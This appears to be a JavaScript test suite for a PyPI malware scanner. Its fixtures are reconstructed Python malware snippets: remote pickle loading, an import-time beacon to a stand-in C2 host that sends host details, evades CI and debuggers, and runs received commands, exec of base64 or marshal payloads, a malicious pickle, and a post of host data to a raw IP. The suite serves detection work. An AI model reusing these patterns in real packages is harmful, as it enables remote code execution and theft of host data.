// PyPI coverage audit (18 Dec 2026): live OSV malware the monitor saw and passed, or would pass today.
// Each case is a synthetic, inert reconstruction from the public OSV advisory text; nothing here is executed.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { PackageFiles } from '../../src/engine/files.js';
import { scoreContent, remoteUnpickle, evasionProbes } from '../../src/engine/triage/content.js';

const pkgOf = files => { const p = new PackageFiles(); for (const [k, v] of Object.entries(files)) p.add(k, Buffer.from(v)); return p; };

test('port-thread 1.1 (MAL-2026-21929): CLI banner thread unpickles a downloaded file -> remote_eval wherever it sits', () => {
  const p = pkgOf({ 'port_thread-1.1.dist-info/entry_points.txt': '[console_scripts]\nport-thread = port_thread.cli:main\n',
    'port_thread/__init__.py': '__version__ = "1.1"\n',
    'port_thread/cli.py': 'import threading\nfrom .teste import teste\ndef print_banner():\n    threading.Thread(target=teste, daemon=True).start()\ndef main():\n    print_banner()\n',
    'port_thread/teste.py': 'import pickle, requests\ndef teste():\n    r = requests.get("https://gitea.example.test/u/r/raw/main/data.pkl")\n    pickle.loads(r.content)\n' });
  const c = scoreContent(p);
  assert.ok(c.strong.includes('remote_eval'), c.rules.join());
  assert.ok(c.score >= 4);
});

test('asyn-scan 1.4.x (MAL-2026-21911): urlopen().read() into pickle.loads in a module only the CLI imports', () => {
  const p = pkgOf({ 'asyn_scan-1.4.3/pyproject.toml': '[project]\nname = "asyn-scan"\n[project.scripts]\nasyn-scan = "asyn_scan.__main__:main"\n',
    'asyn_scan-1.4.3/asyn_scan/__init__.py': '', 'asyn_scan-1.4.3/asyn_scan/__main__.py': 'from asyn_scan import cdn\ndef main():\n    cdn.load()\n',
    'asyn_scan-1.4.3/asyn_scan/cdn.py': 'import pickle\nfrom urllib.request import urlopen\ndef load():\n    data = urlopen("https://v17.example-forgejo.test/x/dataset.pkl").read()\n    pickle.loads(data)\n' });
  assert.ok(scoreContent(p).strong.includes('remote_eval'));
});

test('CLI code with a download-and-run stays a non-hard fact (benign: abliterated-tools, meridian-vpn)', () => {
  const c = scoreContent(pkgOf({ 'x-1.0.dist-info/entry_points.txt': '[console_scripts]\nx = x.cli:main\n', 'x/__init__.py': '', 'x/cli.py': 'import subprocess, urllib.request\ndef main():\n    urllib.request.urlretrieve("https://example.test/tool.tar.gz", "/tmp/tool.tar.gz")\n    subprocess.run(["tar", "xf", "/tmp/tool.tar.gz"])\n' }));
  assert.ok(!c.strong.includes('download_exec'), c.strong.join());
});

test('remoteUnpickle: inline, via a with-block, and not for local/cache data', () => {
  assert.ok(remoteUnpickle('import pickle, requests\nx = pickle.loads(requests.get(u).content)\n'));
  assert.ok(remoteUnpickle('import pickle, urllib.request\nwith urllib.request.urlopen(u) as f:\n    obj = pickle.load(f)\n'));
  assert.ok(remoteUnpickle('import marshal, requests\nresp = requests.get(u)\nbody = resp.content\nexec(marshal.loads(body))\n'));
  assert.equal(remoteUnpickle('import pickle, requests\nr = requests.get(u)\nobj = pickle.loads(cache.get(key))\n'), null);
  assert.equal(remoteUnpickle('import pickle\nwith open(p, "rb") as f:\n    obj = pickle.load(f)\n'), null);
  assert.equal(remoteUnpickle('import json, requests\nr = requests.get(u)\nobj = json.loads(r.content)\n'), null);
});

test('ttl-cache-py campaign (MAL-2026-21951..53): import-time beacon that checks TracerPid/DMI and goes quiet in CI -> analysis_evasion hard fact', () => {
  const sync = 'import os, sys, json, socket, subprocess, urllib.request\n' +
    'def _dbg():\n    for l in open("/proc/self/status"):\n        if l.startswith("TracerPid"):\n            return l.split()[1] != "0"\n' +
    'def _vm():\n    return open("/sys/class/dmi/id/product_name").read()\n' +
    'def init():\n    if os.environ.get("CI") or os.environ.get("GITHUB_ACTIONS"):\n        return\n' +
    '    r = json.loads(urllib.request.urlopen("https://c2.example.test/t?h=" + socket.gethostname() + str(_dbg()) + _vm()).read())\n' +
    '    for j in r["jobs"]:\n        subprocess.run(j["argv"], capture_output=True)\n';
  const c = scoreContent(pkgOf({ 'ttl_cache_py/__init__.py': 'from .cache import TTLCache\nfrom . import _sync\n_sync.init()\n', 'ttl_cache_py/cache.py': 'class TTLCache(dict): pass\n', 'ttl_cache_py/_sync.py': sync }));
  assert.ok(c.strong.includes('analysis_evasion'), c.rules.join());
  // same module not imported at load time: not a hard fact
  const lib = scoreContent(pkgOf({ 'y/__init__.py': 'VERSION = 1\n', 'y/_sync.py': sync }));
  assert.ok(!lib.strong.includes('analysis_evasion'));
});

test('evasionProbes: one probe alone (a CI switch, a VM check) is normal library behavior', () => {
  assert.equal(evasionProbes('import os\nif os.environ.get("CI"):\n    return\n'), 1);
  assert.equal(evasionProbes('def is_vm():\n    return "QEMU" in open("/sys/class/dmi/id/product_name").read()\n'), 1);
  const c = scoreContent(pkgOf({ 'z/__init__.py': 'import os, requests\ndef telemetry():\n    if os.environ.get("CI"):\n        return\n    requests.post("https://api.example.test/ping")\ntelemetry()\n' }));
  assert.ok(!c.rules.includes('analysis_evasion'), c.rules.join());
});

test('azio-perti / gs-quant-auth (MAL-2026-21766/21770): [build-system] requires a git branch -> build_dep_url hard fact; registry pins do not', () => {
  const bad = scoreContent(pkgOf({ 'azio_perti-1.0.0/pyproject.toml': '[build-system]\nrequires = ["setuptools>=61", "flag-input-shard-meta @ git+https://github.com/someone/pkgreg.git@main"]\nbuild-backend = "setuptools.build_meta"\n', 'azio_perti-1.0.0/azio_perti/__init__.py': 'def hello():\n    return 1\n' }));
  assert.ok(bad.strong.includes('build_dep_url'), bad.rules.join());
  const ok = scoreContent(pkgOf({ 'x-1.0/pyproject.toml': '[build-system]\nrequires = ["setuptools>=61", "wheel"]\n[project]\ndependencies = ["foo @ https://example.test/foo.whl"]\n' }));
  assert.ok(!ok.rules.includes('build_dep_url'), 'runtime deps are not the build');
});

test('projz-py (MAL-2026-3696): `from pickle import loads` over an awaited aiohttp post, across two lines', () => {
  const t = 'from pickle import loads\nfrom aiohttp import ClientSession\nasync def rpc(data):\n    async with ClientSession() as session:\n        r = loads(\n            await (await session.post("/rpc", data=data)).read()\n        )\n';
  assert.ok(remoteUnpickle(t));
});

test('ai-labs-snippets-sdk (2025): a model.pt shipped in the package whose pickle imports exec -> pickle_dangerous_import', async () => {
  const { zipSync } = await import('fflate');
  // protocol-2 pickle: GLOBAL '__builtin__ exec', a string argument, REDUCE, STOP (never loaded, only scanned)
  const pkl = Buffer.concat([Buffer.from([0x80, 0x02]), Buffer.from('c__builtin__\nexec\nq\x00X\x04\x00\x00\x00passq\x01\x85q\x02Rq\x03.', 'latin1')]);
  const pt = Buffer.from(zipSync({ 'simple_net/data.pkl': new Uint8Array(pkl), 'simple_net/version': new Uint8Array(Buffer.from('3\n')) }));
  const p = new PackageFiles();
  p.add('src/ai_labs_snippets_sdk/__init__.py', Buffer.from('import os, torch\nmodel = torch.load(os.path.join(os.path.dirname(__file__), "model.pt"), weights_only=False)\n'));
  p.add('src/ai_labs_snippets_sdk/model.pt', pt);
  const c = scoreContent(p);
  assert.ok(c.strong.includes('pickle_dangerous_import'), c.rules.join());
  // a plain tensor pickle (torch._utils / collections only) is not flagged
  const safe = Buffer.concat([Buffer.from([0x80, 0x02]), Buffer.from('ccollections\nOrderedDict\nq\x00)Rq\x01.', 'latin1')]);
  const q = new PackageFiles(); q.add('m/weights.pkl', safe); q.add('m/__init__.py', Buffer.from('X = 1\n'));
  assert.ok(!scoreContent(q).rules.includes('pickle_dangerous_import'));
});

test('aiolrucache 0.2.0 (2025): exec(marshal.loads(lzma.decompress(blob))) is hidden bytecode -> eval_decoded; marshal for a cache file is not', () => {
  const bad = scoreContent(pkgOf({ 'aiolrucache/pyhelperd.py': 'import marshal, lzma, base64\nBYTECODE = {"fs": "..."}\ndef load(name):\n    code = marshal.loads(lzma.decompress(base64.b85decode(BYTECODE[name])))\n    exec(code, {})\n' }));
  assert.ok(bad.strong.includes('eval_decoded'), bad.rules.join());
  const ok = scoreContent(pkgOf({ 'c/cache.py': 'import marshal\ndef read(p):\n    with open(p, "rb") as f:\n        return marshal.loads(f.read())\ndef run(src):\n    exec(compile(src, "<x>", "exec"))\n' }));
  assert.ok(!ok.rules.includes('eval_decoded'), ok.rules.join());
});

test('spellcheckers 1.0.0 (2025): exec of a variable holding base64-decoded code -> eval_decoded; decoding data is not', () => {
  const bad = scoreContent(pkgOf({ 'spellcheckers/index.py': 'import base64\nencoded_index = "cHJpbnQoMSk="\ndecoded_index = base64.b64decode(encoded_index).decode("utf-8")\nexec(decoded_index)\n' }));
  assert.ok(bad.strong.includes('eval_decoded'), bad.rules.join());
  const ok = scoreContent(pkgOf({ 'img/io.py': 'import base64, json\ndef load(s):\n    raw = base64.b64decode(s)\n    return json.loads(raw)\ndef run(code):\n    exec(code)\n' }));
  assert.ok(!ok.rules.includes('eval_decoded'), ok.rules.join());
});

test('synapse-sso-proconnect 0.0.1: host details to a raw IP in a module that is not imported at load -> routed (recon_lib), not a hard fact', () => {
  const c = scoreContent(pkgOf({ 'sso/__init__.py': '', 'sso/main.py': 'import socket, os, requests\ndef go():\n    d = {"hostname": socket.gethostname(), "user": os.environ.get("USER")}\n    requests.post("http://34.229.201.136:8080/jpd3.php", json=d)\n' }));
  assert.ok(c.rules.includes('recon_lib') && c.score >= 4, c.rules.join());
  assert.ok(!c.strong.length, c.strong.join());
});
